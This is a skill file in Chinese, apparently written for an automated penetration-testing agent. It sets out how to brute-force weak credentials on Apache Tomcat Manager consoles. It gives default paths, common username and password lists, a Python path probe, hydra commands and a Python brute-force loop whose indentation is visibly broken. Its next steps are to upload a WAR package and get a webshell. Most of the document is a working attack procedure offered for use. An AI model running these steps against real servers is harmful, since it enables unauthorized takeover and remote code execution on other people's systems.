---
name: tomcat_mgr_brute
description: 在发现Tomcat服务且确认/manager/html等后台路径存在后，进行弱口令爆破
---

# Tomcat Manager 弱口令爆破

## 功能

对Tomcat Manager / Manager HTML / Host Manager 后台进行弱口令爆破，获取管理权限。

## 平台兼容性

| 平台 | 兼容性 | 工具 |
|------|--------|------|
| Linux | ✅ 原生支持 | hydra, nmap, python |
| Windows | ✅ 支持 | hydra(WSL), python |
| macOS | ✅ 原生支持 | hydra |

## 漏洞信息

- **默认路径**: `/manager/html`, `/host-manager/html`, `/manager/text`
- **常见账号**: `tomcat`, `admin`, `manager`, `role1`
- **常见密码**: `tomcat`, `admin`, `s3cret`, `password`, `123456`
- **认证方式**: HTTP Basic/Digest

## 前置条件

- 目标 8080 端口开放
- 识别为 Apache Tomcat
- 发现 Manager 路径存在

## 使用步骤

### 步骤 1: 路径探测

```python
import urllib.request

paths = ['/manager/html', '/host-manager/html', '/manager/text']
for path in paths:
    req = urllib.request.Request(f'http://{target_ip}:8080{path}')
    try:
     resp = urllib.request.urlopen(req, timeout=10)
     print(f'{path} -> {resp.status}')
    except urllib.error.HTTPError as e:
     print(f'{path} -> {e.code} (需要认证)')
    except Exception as e:
     print(f'{path} -> 不可达')
```

### 步骤 2: Hydra 爆破 Basic 认证

```bash
# 使用常见账号密码
hydra -l tomcat -P passwords.txt {target_ip} http-get /manager/html

# 多账号多密码
hydra -L tomcat_users.txt -P tomcat_passwords.txt {target_ip} http-get /manager/html

# 同时爆破多个路径
hydra -l tomcat -P passwords.txt {target_ip} http-get /host-manager/html
```

### 步骤 3: Python 自定义爆破

```python
import urllib.request
import base64

users = ['tomcat', 'admin', 'manager', 'role1']
passwords = ['tomcat', 'admin', 's3cret', 'password', '123456']

for user in users:
    for pwd in passwords:
     creds = base64.b64encode(f'{user}:{pwd}'.encode()).decode()
     req = urllib.request.Request(
     f'http://{target_ip}:8080/manager/html',
       headers={'Authorization': f'Basic {creds}'}
    )
     try:
      resp = urllib.request.urlopen(req, timeout=10)
         if resp.status == 200:
           print(f'[成功] {user}:{pwd}')
        break
     except urllib.error.HTTPError as e:
      if e.code == 401:
        continue
     except Exception as e:
     pass
```

## 成功标志

- 返回 HTTP 200 且页面包含 "Tomcat Web Application Manager"
- Hydra 输出成功凭据

## 验证成功后动作

1. 登录 Manager 后台
2. 使用 `tomcat_cve_2017_12615_put_rce` 尝试上传 WAR 包 getshell
3. 或使用 `webshell_deploy` 部署恶意应用

## 关联 Skill

- `tomcat_cve_2017_12615_put_rce`: PUT方式写webshell
- `webshell_deploy`: WAR包部署getshell
- `file_upload_bypass`: 配合Manager后台上传
